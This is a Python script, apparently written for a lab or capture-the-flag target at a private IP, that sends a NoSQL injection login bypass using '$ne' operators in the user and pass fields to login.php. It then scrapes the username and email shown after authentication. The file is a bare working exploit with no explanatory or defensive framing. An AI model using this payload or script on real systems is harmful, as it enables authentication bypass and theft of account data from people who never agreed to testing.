import requests
import re
import sys
from requests.exceptions import (
    ConnectionError, Timeout, HTTPError, RequestException
)
from urllib.parse import unquote_plus


def extract_from_html(html, label):
    pattern = re.compile(rf"<td>\s*{re.escape(label)}\s*</td>\s*<td>\s*([^<]*)\s*</td>", re.IGNORECASE)
    data = pattern.search(html)
    return data.group(1)


url = "http://10.10.134.174/login.php"

data = [
    ("user[$ne]", "admain"),
    ("pass[$ne]", "abcd"),
    ("remember", "on")
]

session = requests.Session()

# Prepare request before sending
req = requests.Request("POST", url, data=data)
prepped = session.prepare_request(req)

print("Encoded body:", prepped.body)
print("Decoded body:", unquote_plus(prepped.body))

try: 
    response = session.send(prepped, timeout=(5,10))
except KeyboardInterrupt:
    # print(e)
    print("\nOperation cancelled by user (KeyboardInterrupt). Exiting.")
    sys.exit(1)

except ConnectionError as ce:
    print("Connection failed:", ce)
    sys.exit(2)

except Timeout as te:
    print("Request timed out:", te)
    sys.exit(3)

except RequestException as rexc:
    # catches other requests exceptions
    print("Requests error:", rexc)
    sys.exit(4)

except Exception as e:
    # fallback for any other unexpected exception
    print("Unexpected error:", e)
    sys.exit(5)

# If we reach here, response may be set (even for HTTPError we kept it)
if response is None:
    print("No response object available — request did not run.")
    sys.exit(6)

if response.history:
    for r in response.history:
        print("Redirected:", r.status_code, r.headers.get("Location"))


print("Final Response:", response.status_code)
html = response.text


print(f"Username: {extract_from_html(html=html, label="User:")}")
print(f"Email: {extract_from_html(html=html, label="email:")}")
# print(f"Full Name: {extract_from_html(html=html, label="Full Name:")}")
